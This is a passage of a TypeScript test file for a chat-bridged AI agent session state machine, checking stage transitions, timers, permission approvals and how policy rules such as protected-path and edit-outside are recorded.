  groups: (play: Play) => ({ type: 'groups', groups: [4242, 4243], readAt: play.now }),
  opened: () => opened,
  open_failed: () => ({ type: 'open_failed', message: 'the agent did not start' }),
  'agent session': () => agent({ type: 'session', agentSessionId: 'agent-session-2', model: MODEL }),
  'agent turn_start': () => agent({ type: 'turn_start' }),
  'agent text': () => text('working on it'),
  'agent step': () => agent({ type: 'step', id: 'tool-9', phase: 'start', label: 'Bash ls' }),
  'agent usage': () => agent({ type: 'usage', inputTokens: 100, outputTokens: 20 }),
  'agent turn_end': () => completed,
  'agent fatal': () => fatal(true),
  agent_ended: () => ended,
  permission: () => ask(requestOf('Bash')),
  permission_void: (play: Play) => ({
    type: 'permission_void',
    callId: play.state.approvals[0]?.callId ?? 'call-none',
  }),
  send_failed: () => ({ type: 'send_failed', id: 'm-1' }),
  mode_applied: () => ({ type: 'mode_applied', when: 'next_turn' }),
  posted: () => ({ type: 'posted', slot: 'control', ref: ref(OTHER_TS) }),
  post_failed: (play: Play) => ({
    type: 'post_failed',
    slot: { approval: play.state.approvals[0]?.record.id ?? 'apr-none' },
  }),
  thread_gone: () => threadGone,
} as const satisfies Record<string, (play: Play) => SessionInput>;

type Kind = keyof typeof INPUTS;

const KINDS = Object.keys(INPUTS) as Kind[];

/**
 * What every input does in every example state: the stage afterwards, and the effects in order
 * (`words`). The examples are in `EXAMPLES`; `waiting` is the stage `waiting_approval`, and
 * `closing` and `stopping` are the two ways into the stage `closing`.
 */
const TABLE: Readonly<Record<Kind, Readonly<Record<Example, string>>>> = {
  begin: {
    dormant: 'queued: say:control slot_request activity',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running: log:warn agent_send',
    waiting: 'running: log:warn decide:superseded start:turn activity start:tick',
    idle: 'running: log:warn agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: log:warn',
    stopping: 'closing: log:warn',
    failed: 'failed: log:warn say:cannot_continue',
  },
  message: {
    dormant: 'queued: slot_request activity',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: agent_send',
    waiting: 'running: decide:superseded start:turn activity start:tick',
    idle: 'running: agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: say:cannot_continue',
  },
  retract: {
    dormant: 'dormant: -',
    queued: 'dormant: say:retracted slot_release done:cancelled stop:tick',
    opening: 'opening: say:retracted',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'stop owner': {
    dormant: 'dormant: say:nothing_running',
    queued: 'dormant: slot_release done:cancelled stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: say:nothing_running',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: say:nothing_running',
  },
  'stop shutdown': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'stop timeout': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'stop approval_expired': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick say:stopped',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'stop thread_gone': {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  set_mode: {
    dormant: 'dormant: say:mode_changed',
    queued: 'queued: redraw_control activity say:mode_changed',
    opening: 'opening: redraw_control activity say:mode_changed',
    running: 'running: agent_set_mode redraw_control activity say:mode_changed',
    waiting:
      'running: agent_set_mode redraw_control activity decide:allowed start:turn activity start:tick say:mode_changed',
    idle: 'idle: agent_set_mode redraw_control say:mode_changed',
    closing: 'closing: redraw_control say:mode_changed',
    stopping: 'closing: redraw_control activity say:mode_changed',
    failed: 'failed: redraw_control say:mode_changed',
  },
  approval_click: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'running: decide:approved start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  resume: {
    dormant: 'queued: slot_request activity',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'running: agent_send activity start:turn start:tick stop:idle',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: say:cannot_continue',
  },
  fresh: {
    dormant: 'dormant: say:fresh_start',
    queued: 'queued: say:busy',
    opening: 'opening: say:busy',
    running: 'running: say:busy',
    waiting: 'waiting_approval: say:busy',
    idle: 'closing: agent_close say:fresh_start',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'dormant: say:fresh_start',
  },
  'slot granted': {
    dormant: 'dormant: slot_release',
    queued: 'opening: agent_open activity',
    opening: 'opening: slot_release',
    running: 'running: slot_release',
    waiting: 'waiting_approval: slot_release',
    idle: 'idle: slot_release',
    closing: 'closing: slot_release',
    stopping: 'closing: slot_release',
    failed: 'failed: slot_release',
  },
  'slot not granted': {
    dormant: 'dormant: -',
    queued: 'queued: activity',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  evict: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'timer idle': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'timer turn': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'timer tick': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: activity start:tick',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'timer remind': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: say:approval_reminder',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  'timer expire': {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'closing: decide:expired agent_stop stop:turn activity',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  wake: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: say:offline_gap',
    waiting: 'waiting_approval: say:offline_gap',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: say:offline_gap',
    failed: 'failed: -',
  },
  groups: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  opened: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'running: agent_set_mode agent_send activity start:turn start:tick',
    running: 'running: log:warn',
    waiting: 'waiting_approval: log:warn',
    idle: 'idle: log:warn',
    closing: 'closing: log:warn',
    stopping: 'closing: log:warn',
    failed: 'failed: log:warn',
  },
  open_failed: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'dormant: done:failed stop:tick slot_release say:open_failed',
    running: 'running: log:warn',
    waiting: 'waiting_approval: log:warn',
    idle: 'idle: log:warn',
    closing: 'closing: log:warn',
    stopping: 'closing: log:warn',
    failed: 'failed: log:warn',
  },
  'agent session': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: log:warn',
  },
  'agent turn_start': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'running: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: log:warn',
  },
  'agent text': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running: activity',
    waiting: 'waiting_approval: activity',
    idle: 'running: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing: activity',
    failed: 'failed: log:warn',
  },
  'agent step': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'running: activity',
    waiting: 'waiting_approval: activity',
    idle: 'running: stop:idle start:turn start:tick activity',
    closing: 'closing: -',
    stopping: 'closing: activity',
    failed: 'failed: log:warn',
  },
  'agent usage': {
    dormant: 'dormant: usage log:warn',
    queued: 'queued: usage log:warn',
    opening: 'opening: usage log:warn',
    running: 'running: usage',
    waiting: 'waiting_approval: usage',
    idle: 'idle: usage',
    closing: 'closing: usage',
    stopping: 'closing: usage',
    failed: 'failed: usage log:warn',
  },
  'agent turn_end': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'idle: done:completed stop:tick stop:turn say:no_answer start:idle',
    waiting: 'idle: decide:cancelled done:completed stop:tick stop:turn say:no_answer start:idle',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: done:completed stop:tick stop:turn',
    failed: 'failed: log:warn',
  },
  'agent fatal': {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'closing: done:failed stop:tick',
    waiting: 'closing: decide:cancelled done:failed stop:tick',
    idle: 'closing: -',
    closing: 'closing: -',
    stopping: 'closing: done:failed stop:tick',
    failed: 'failed: log:warn',
  },
  agent_ended: {
    dormant: 'dormant: log:warn',
    queued: 'queued: log:warn',
    opening: 'opening: log:warn',
    running: 'dormant: done:interrupted stop:tick stop:idle stop:turn slot_release',
    waiting: 'dormant: decide:cancelled done:interrupted stop:tick stop:idle stop:turn slot_release',
    idle: 'dormant: stop:idle stop:turn stop:tick slot_release',
    closing: 'dormant: stop:idle stop:turn stop:tick slot_release',
    stopping: 'dormant: done:interrupted stop:tick stop:idle stop:turn say:stopped slot_release',
    failed: 'failed: log:warn',
  },
  permission: {
    dormant: 'dormant: permit:deny log:info',
    queued: 'queued: permit:deny log:info',
    opening: 'opening: permit:deny log:info',
    running: 'waiting_approval: put:pending say:approval stop:turn activity',
    waiting: 'waiting_approval: put:pending say:approval',
    idle: 'idle: permit:deny log:info',
    closing: 'closing: permit:deny log:info',
    stopping: 'closing: permit:deny log:info',
    failed: 'failed: permit:deny log:info',
  },
  permission_void: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'running: decide:cancelled start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  send_failed: {
    dormant: 'dormant: say:send_again',
    queued: 'queued: say:send_again',
    opening: 'opening: say:send_again',
    running: 'running: say:send_again',
    waiting: 'waiting_approval: say:send_again',
    idle: 'idle: say:send_again',
    closing: 'closing: say:send_again',
    stopping: 'closing: -',
    failed: 'failed: say:send_again',
  },
  mode_applied: {
    dormant: 'dormant: -',
    queued: 'queued: redraw_control',
    opening: 'opening: redraw_control',
    running: 'running: redraw_control',
    waiting: 'waiting_approval: redraw_control',
    idle: 'idle: redraw_control',
    closing: 'closing: redraw_control',
    stopping: 'closing: redraw_control',
    failed: 'failed: redraw_control',
  },
  posted: {
    dormant: 'dormant: redraw_control',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'waiting_approval: -',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  post_failed: {
    dormant: 'dormant: -',
    queued: 'queued: -',
    opening: 'opening: -',
    running: 'running: -',
    waiting: 'running: decide:cancelled say:approval_unshowable start:turn activity start:tick',
    idle: 'idle: -',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
  thread_gone: {
    dormant: 'dormant: -',
    queued: 'dormant: slot_release done:interrupted stop:tick',
    opening: 'opening: -',
    running: 'closing: agent_stop stop:turn activity',
    waiting: 'closing: decide:cancelled agent_stop stop:turn activity',
    idle: 'closing: agent_close',
    closing: 'closing: -',
    stopping: 'closing: -',
    failed: 'failed: -',
  },
};

/** Every input type by name: an input type added to the contract has to be added here. */
const INPUT_TYPES: Readonly<Record<SessionInput['type'], true>> = {
  begin: true,
  message: true,
  retract: true,
  stop: true,
  set_mode: true,
  approval_click: true,
  resume: true,
  fresh: true,
  slot: true,
  evict: true,
  timer: true,
  wake: true,
  groups: true,
  opened: true,
  open_failed: true,
  agent: true,
  agent_ended: true,
  permission: true,
  permission_void: true,
  send_failed: true,
  mode_applied: true,
  posted: true,
  post_failed: true,
  thread_gone: true,
};

const EVENT_TYPES: Readonly<Record<AgentEvent['type'], true>> = {
  session: true,
  turn_start: true,
  text: true,
  step: true,
  usage: true,
  turn_end: true,
  fatal: true,
};

const TIMER_KINDS: Readonly<Record<TimerKind, true>> = {
  idle: true,
  turn: true,
  tick: true,
  remind: true,
  expire: true,
};

describe('every input in every stage', () => {
  it('has a row for every pair of an input and an example state, and for nothing else', () => {
    assert.deepEqual(Object.keys(TABLE).sort(), [...KINDS].sort());
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const row = TABLE[kind]?.[example];
        assert.equal(typeof row, 'string', `${kind} in ${example} has no expectation`);
        assert.match(row, /^\w+: \S/, `${kind} in ${example}`);
      }
      assert.deepEqual(Object.keys(TABLE[kind]).sort(), [...EXAMPLE_NAMES].sort(), kind);
    }
  });

  it('has an input of every type, every event of an agent, every timer and every reason of a stop', () => {
    const types = new Set<string>();
    const events = new Set<string>();
    const timers = new Set<string>();
    const reasons = new Set<string>();
    const slots = new Set<boolean>();
    for (const kind of KINDS) {
      const input: SessionInput = INPUTS[kind](waiting());
      types.add(input.type);
      if (input.type === 'agent') events.add(input.event.type);
      if (input.type === 'timer') timers.add(timerKind(input.name));
      if (input.type === 'stop') reasons.add(input.reason);
      if (input.type === 'slot') slots.add(input.granted);
    }
    assert.deepEqual([...types].sort(), Object.keys(INPUT_TYPES).sort());
    assert.deepEqual([...events].sort(), Object.keys(EVENT_TYPES).sort());
    assert.deepEqual([...timers].sort(), Object.keys(TIMER_KINDS).sort());
    assert.deepEqual([...reasons].sort(), [...REASONS].sort());
    assert.deepEqual([...slots].sort(), [false, true]);
  });

  it('is played from every stage, and from both ways into closing', () => {
    const stages = new Set(EXAMPLE_NAMES.map((name) => EXAMPLES[name]().stage));
    assert.deepEqual([...stages].sort(), [...STAGES].sort());
    assert.notEqual(closing().state.turn, stopping().state.turn);
  });

  for (const kind of KINDS) {
    it(`${kind}: the stage afterwards and the effects, in every example state`, () => {
      const actual: Record<string, string> = {};
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        const effects = play.send(INPUTS[kind](play));
        actual[example] = `${play.stage}: ${words(effects)}`;
      }
      assert.deepEqual(actual, TABLE[kind]);
    });
  }
});

// ----------------------------------------------------------------------------- deciding an approval

type Decided = Exclude<ApprovalState, 'pending'>;

/**
 * Every way an open approval ends: what ends it, how the record reads afterwards, what the agent
 * is told, and the rule the record names: the rule of the policy where the policy decided, and
 * none where the owner did or nobody did.
 */
const WAYS: readonly [
  what: string,
  tool: string,
  decide: (play: Play) => SessionEffect[],
  state: Decided,
  answer: 'allow' | DenyReason,
  rule?: PolicyRule,
][] = [
  [
    'the owner denies',
    'Bash',
    (play) => play.send(click(approvalId(play), 'deny')),
    'denied',
    { why: 'denied' },
  ],
  [
    'the owner approves',
    'Bash',
    (play) => play.send(click(approvalId(play), 'approve')),
    'approved',
    'allow',
  ],
  [
    'the owner approves what the policy now refuses',
    'Bash',
    (play) => {
      play.policy = () => ({ verdict: 'deny', rule: 'protected-path' });
      return play.send(click(approvalId(play), 'approve'));
    },
    'denied',
    { why: 'policy', rule: 'protected-path' },
    'protected-path',
  ],
  [
    'the owner replies in the thread',
    'Bash',
    (play) => play.send(reply('m-2', 'use the other file')),
    'superseded',
    { why: 'answered', text: 'use the other file' },
  ],
  [
    'the owner switches to automatic and the policy allows',
    'Bash',
    (play) => play.send(setMode('auto')),
    'allowed',
    'allow',
    'command-auto',
  ],
  [
    'the owner switches to automatic and the policy refuses',
    'Fickle',
    (play) => play.send(setMode('auto')),
    'denied',
    { why: 'policy', rule: 'edit-outside' },
    'edit-outside',
  ],
  ['the owner stops the task', 'Bash', (play) => play.send(stop('owner')), 'cancelled', { why: 'cancelled' }],
  ['the bridge shuts down', 'Bash', (play) => play.send(stop('shutdown')), 'cancelled', { why: 'cancelled' }],
  ['the thread is gone', 'Bash', (play) => play.send(threadGone), 'cancelled', { why: 'cancelled' }],
  [
    'the driver says the call no longer waits',
    'Bash',
    (play) => play.send({ type: 'permission_void', callId: openApproval(play).callId }),
    'cancelled',
    { why: 'cancelled' },
  ],
  [
    'nobody decides in time',
    'Bash',
    (play) => {
      play.pass(LIMITS.approvalTtlMs);
      return play.send(fire(`expire:${approvalId(play)}`));
    },
    'expired',
    { why: 'expired' },
  ],
  ['the turn ends', 'Bash', (play) => play.send(completed), 'cancelled', { why: 'cancelled' }],
  ['the agent dies', 'Bash', (play) => play.send(fatal(true)), 'cancelled', { why: 'cancelled' }],
  ['the agent has ended', 'Bash', (play) => play.send(ended), 'cancelled', { why: 'cancelled' }],
  [
    'the card cannot be posted',
    'Bash',
    (play) => play.send({ type: 'post_failed', slot: { approval: approvalId(play) } }),
    'cancelled',
    { why: 'not_shown' },
  ],
];

/** Every rule of the policy by name: a rule added to the policy has to be added here. */
const POLICY_RULES: Readonly<Record<PolicyRule, true>> = {
  'path-unresolvable': true,
  'protected-path': true,
  'escalation-unavailable': true,
  escalation: true,
  unclassified: true,
  'network-allowlisted': true,
  network: true,
  'read-unknown-paths': true,
  'read-in-cwd': true,
  'read-outside': true,
  'edit-unknown-paths': true,
  'edit-outside': true,
  'edit-execution-path': true,
  edit: true,
  'edit-auto': true,
  'command-unknown': true,
  'command-read-only': true,
  command: true,
  'command-auto': true,
};

describe('deciding an approval', () => {
  it('stores the decided record, answers the agent, stops its timers and replaces its card, in that order', () => {
    const play = waiting();
    const open = openApproval(play);
    const id = open.record.id;
    play.pass(MINUTE);
    const effects = play.send(click(id, 'deny'));
    assert.deepEqual(effects.slice(0, 6), [
      { type: 'put_approval', record: { ...open.record, state: 'denied', resolvedAt: play.now } },
      {
        type: 'permit',
        callId: open.callId,
        decision: { allow: false, message: denyMessage({ why: 'denied' }) },
      },
      {
        type: 'log',
        level: 'info',
        message: 'permit',
        fields: {
          callId: open.callId,
          tool: 'Bash',
          kind: 'command',
          answer: 'deny',
          approvalId: id,
          state: 'denied',
        },
      },
      { type: 'timer', name: `remind:${id}`, ms: null },
      { type: 'timer', name: `expire:${id}`, ms: null },
      { type: 'approval_outcome', refs: [ref(CARD_TS)], state: 'denied', summary: 'Bash summary' },
    ]);
    assert.deepEqual(play.state.approvals, []);
    assert.deepEqual(play.state.decidedEarly, []);
  });

  for (const [what, tool, decide, state, answer, rule] of WAYS) {
    const named = rule === undefined ? 'names no rule' : `names the rule ${rule}`;
    it(`${what}: the record is ${state} and ${named}, and the agent is answered once, in the words for it`, () => {
      const play = waiting({}, tool);
      const open = openApproval(play);
      const effects = decide(play);
      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.deepEqual(stored.record, {
        ...open.record,
        state,
        resolvedAt: play.now,
        ...(rule === undefined ? {} : { rule }),
      });
      const permit = permitOf(effects);
      assert.equal(permit.callId, open.callId);
      if (answer === 'allow') {
        assert.deepEqual(permit.decision, { allow: true });
        assert.equal(permit.subjectHash, sha256(approvalSubject(open.request)));
      } else {
        assert.equal(denial(permit), denyMessage(answer));
        assert.equal(permit.subjectHash, undefined);
      }
      assert.ok(
        effects.indexOf(stored) < effects.indexOf(permit),
        'the record is stored before the agent hears',
      );
      assert.deepEqual(permitLog(effects).fields?.answer, answer === 'allow' ? 'allow' : 'deny');
      assert.deepEqual(permitLog(effects).fields?.approvalId, open.record.id);
      assert.deepEqual(play.state.approvals, []);
      assert.equal(play.state.turn?.waitingSince, undefined);
    });
  }

  it('names every way an approval can end', () => {
    const states: Record<Decided, true> = {
      approved: true,
      allowed: true,
      denied: true,
      superseded: true,
      expired: true,
      cancelled: true,
    };
    assert.deepEqual([...new Set(WAYS.map((way) => way[3]))].sort(), Object.keys(states).sort());
  });

  it('names no rule in the record that is not one short word, as every rule of the policy is', () => {
    for (const rule of ['Not A Rule', 'edit outside', '', 'x'.repeat(65)]) {
      const play = waiting();
      play.policy = () => untyped<Decision>({ verdict: 'deny', rule });
      const effects = play.send(click(approvalId(play), 'approve'));
      const stored = only(of(effects, 'put_approval'), 'record stored');
      assert.equal(stored.record.state, 'denied', rule);
      assert.equal('rule' in stored.record, false, rule);
    }
  });

  it('names every rule of the policy in the record of what that rule decided', () => {
    for (const rule of Object.keys(POLICY_RULES) as PolicyRule[]) {
      // The owner approves, and the policy refuses by this rule.
      const refused = waiting();
      refused.policy = () => ({ verdict: 'deny', rule });
      const denied = only(
        of(refused.send(click(approvalId(refused), 'approve')), 'put_approval'),
        'record stored',
      );
      assert.deepEqual([denied.record.state, denied.record.rule], ['denied', rule]);
      // The owner switches to automatic mode, and the policy allows by this rule.
      const switched = waiting();
      switched.policy = () => ({ verdict: 'allow', rule });
      const allowed = only(of(switched.send(setMode('auto')), 'put_approval'), 'record stored');
      assert.deepEqual([allowed.record.state, allowed.record.rule], ['allowed', rule]);
    }
  });

  it('goes on with the turn once no approval is open: the wait does not count against the limit', () => {
    const play = running();
    play.pass(10 * MINUTE);
    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    assert.equal(play.state.turn?.waitingSince, play.now);
    play.pass(30 * MINUTE);
    const effects = play.send(click(approvalId(play), 'approve'));
    assert.equal(words(effects), 'decide:approved start:turn activity start:tick');
    assert.equal(play.stage, 'running');
    const turn = play.state.turn;
    assert.ok(turn);
    assert.equal(turn.waitingSince, undefined);
    assert.equal(turn.uncountedMs, 30 * MINUTE);
    assert.equal(workedMs(turn, play.now), 10 * MINUTE);
    assert.deepEqual(of(effects, 'timer').slice(-2), [
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs - 10 * MINUTE },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);
  });

  it('stays in the wait while another approval is open', () => {
    const play = waiting();
    play.send(ask(requestOf('Edit')));
    const since = play.state.turn?.waitingSince;
    play.pass(MINUTE);
    const effects = play.send(click(approvalId(play), 'deny'));
    assert.equal(words(effects), 'decide:denied');
    assert.equal(play.stage, 'waiting_approval');
    assert.equal(play.state.approvals.length, 1);
    assert.equal(play.state.turn?.waitingSince, since);
    assert.equal(play.timers.has('turn'), false);
  });

  it('keeps the outcome of an approval whose card is not posted yet, for the moment it is', () => {
    const play = running();
    play.send(ask(requestOf('Bash')));
    const open = openApproval(play);
    const effects = play.send(click(open.record.id, 'deny', ref(OTHER_TS)));
    // The click came from a card, so that card is replaced; the place is still stored by `posted`.
    assert.equal(words(effects), 'decide:denied start:turn activity start:tick');
    assert.deepEqual(only(of(effects, 'approval_outcome'), 'outcome').refs, [ref(OTHER_TS)]);
    assert.deepEqual(play.state.decidedEarly, [
      {
        id: open.record.id,
        state: 'denied',
        record: { ...open.record, state: 'denied', resolvedAt: play.now },
      },
    ]);

    // Where the policy decided, the record that is kept names the rule, as the outcome does.
    const refused = running();
    refused.send(ask(requestOf('Fickle')));
    const fickle = openApproval(refused);
    refused.send(setMode('auto'));
    assert.deepEqual(refused.state.decidedEarly, [
      {
        id: fickle.record.id,
        state: 'denied',
        rule: 'edit-outside',
        record: { ...fickle.record, state: 'denied', resolvedAt: refused.now, rule: 'edit-outside' },
      },
    ]);
  });

  it('replaces the clicked message as well when it is not the recorded card', () => {
    const elsewhere = waiting();
    const outcome = only(
      of(elsewhere.send(click(approvalId(elsewhere), 'approve', ref(OTHER_TS))), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(outcome.refs, [ref(CARD_TS), ref(OTHER_TS)]);

    const onTheCard = waiting();
    const same = only(
      of(onTheCard.send(click(approvalId(onTheCard), 'approve')), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(same.refs, [ref(CARD_TS)]);

    const nowhere = waiting();
    const unknown = only(
      of(
        nowhere.send(click(approvalId(nowhere), 'approve', untyped<MessageRef>({ channel: 7 }))),
        'approval_outcome',
      ),
      'outcome',
    );
    assert.deepEqual(unknown.refs, [ref(CARD_TS)]);

    // The same timestamp in another conversation is another message.
    const abroad = waiting();
    const far = { channel: 'D0000000002', ts: CARD_TS };
    const both = only(
      of(abroad.send(click(approvalId(abroad), 'approve', far)), 'approval_outcome'),
      'outcome',
    );
    assert.deepEqual(both.refs, [ref(CARD_TS), far]);
  });

  it('answers the oldest request with the reply and the others with the word that the owner answered', () => {
    const play = waiting();
    play.send(ask(requestOf('Edit')));
    play.send(ask(requestOf('WebFetch')));
    const [oldest, second, third] = play.state.approvals;
    assert.ok(oldest && second && third);
    const effects = play.send(reply('m-2', 'not like this'));
    assert.equal(
      words(effects),
      'decide:superseded decide:superseded:unposted decide:superseded:unposted start:turn activity start:tick',
    );
    const permits = of(effects, 'permit');
    assert.deepEqual(
      permits.map((permit) => [permit.callId, denial(permit)]),
      [
        [oldest.callId, denyMessage({ why: 'answered', text: 'not like this' })],
        [second.callId, denyMessage({ why: 'answered_elsewhere' })],
        [third.callId, denyMessage({ why: 'answered_elsewhere' })],
      ],
    );
    // The reply answered the requests. It is not sent to the agent as a message of its own.
    assert.deepEqual(of(effects, 'agent_send'), []);
    assert.deepEqual(play.state.record.waiting, []);
    assert.equal(play.stage, 'running');
  });
});

// ----------------------------------------------------------------------------- permission requests

/** What becomes of a request, by the example state it arrives in: it is judged only while a turn is in progress. */
const WHERE_JUDGED: Readonly<Record<Example, 'judged' | 'no_turn' | 'cancelled'>> = {
  dormant: 'no_turn',
  queued: 'no_turn',
  opening: 'no_turn',
  running: 'judged',
  waiting: 'judged',
  idle: 'no_turn',
  closing: 'cancelled',
  stopping: 'cancelled',
  failed: 'no_turn',
};

/**
 * The decision table of a request that arrives during a turn: the tool (its verdicts are in
 * `VERDICTS`; `Unknown` makes the judge throw), the mode of the record, whether automatic mode is
 * available on the machine; then the mode the judge is asked under, what becomes of the request,
 * and the rule that is logged.
 */
const REQUESTS: readonly [
  tool: string,
  mode: Mode,
  autoAvailable: boolean,
  judgedUnder: Mode,
  outcome: 'allow' | 'ask' | 'deny',
  rule: PolicyRule,
][] = [
  ['Read', 'ask', true, 'ask', 'allow', 'read-in-cwd'],
  ['Read', 'auto', true, 'auto', 'allow', 'read-in-cwd'],
  ['Read', 'ask', false, 'ask', 'allow', 'read-in-cwd'],
  ['Read', 'auto', false, 'ask', 'allow', 'read-in-cwd'],
  ['Edit', 'ask', true, 'ask', 'ask', 'edit'],
  ['Edit', 'auto', true, 'auto', 'allow', 'edit-auto'],
  ['Edit', 'ask', false, 'ask', 'ask', 'edit'],
  ['Edit', 'auto', false, 'ask', 'ask', 'edit'],
  ['Bash', 'ask', true, 'ask', 'ask', 'command'],
  ['Bash', 'auto', true, 'auto', 'allow', 'command-auto'],
  ['Bash', 'ask', false, 'ask', 'ask', 'command'],
  ['Bash', 'auto', false, 'ask', 'ask', 'command'],
  ['WebFetch', 'ask', true, 'ask', 'ask', 'network'],
  ['WebFetch', 'auto', true, 'auto', 'ask', 'network'],
  ['WebFetch', 'auto', false, 'ask', 'ask', 'network'],
  ['Secret', 'ask', true, 'ask', 'deny', 'protected-path'],
  ['Secret', 'auto', true, 'auto', 'deny', 'protected-path'],
  ['Secret', 'auto', false, 'ask', 'deny', 'protected-path'],
  ['Escape', 'ask', true, 'ask', 'deny', 'escalation-unavailable'],
  ['Escape', 'auto', true, 'auto', 'deny', 'escalation-unavailable'],
  ['Lost', 'ask', true, 'ask', 'deny', 'path-unresolvable'],
  ['Lost', 'auto', true, 'auto', 'deny', 'path-unresolvable'],
